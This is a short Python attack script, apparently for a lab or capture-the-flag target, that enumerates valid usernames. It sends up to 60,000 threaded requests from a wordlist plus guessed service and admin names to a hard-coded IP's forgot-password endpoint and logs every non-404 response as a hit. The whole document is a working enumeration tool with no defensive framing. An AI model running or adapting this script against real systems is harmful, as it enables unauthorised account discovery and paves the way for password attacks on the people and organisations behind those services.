import concurrent.futures
import json
import os
import threading
import requests

BASE_URL = "http://23.179.17.92:5000/forgot-password"
WORDLIST = "bigkeys.txt"
MAX_WORKERS = 40
TIMEOUT = 0.9
BATCH_LIMIT = 60000

lock = threading.Lock()
checked = 0
hits = []


def check_username(username: str):
    global checked
    try:
        r = requests.post(
            BASE_URL,
            json={"username": username},
            timeout=TIMEOUT,
        )
        code = r.status_code
        if code != 404:
            with lock:
                hits.append((username, code, r.text[:300]))
                print(f"HIT username={username!r} code={code} body={r.text[:200]!r}", flush=True)
        with lock:
            checked += 1
            if checked % 1000 == 0:
                print(f"PROGRESS checked={checked} hits={len(hits)}", flush=True)
    except Exception:
        with lock:
            checked += 1
            if checked % 1000 == 0:
                print(f"PROGRESS checked={checked} hits={len(hits)}", flush=True)


def load_candidates(path: str):
    out = []
    seen = set()
    if os.path.exists(path):
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                u = line.strip()
                if not u:
                    continue
                if len(u) > 40:
                    continue
                if u in seen:
                    continue
                seen.add(u)
                out.append(u)

    # Add extra likely service-style usernames.
    extras = [
        "svc",
        "svc_admin",
        "svc-vault",
        "vaultsvc",
        "internal",
        "internaladmin",
        "securevault",
        "vaultadmin",
        "operator",
        "manager",
        "support",
        "admin",
        "administrator",
    ]
    for u in extras:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out


def main():
    users = load_candidates(WORDLIST)
    users = users[:BATCH_LIMIT]
    print(f"TOTAL_CANDIDATES={len(users)}", flush=True)

    with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_WORKERS) as ex:
        list(ex.map(check_username, users))

    print(f"DONE checked={checked} hits={len(hits)}", flush=True)
    for h in hits:
        print(h, flush=True)


if __name__ == "__main__":
    main()
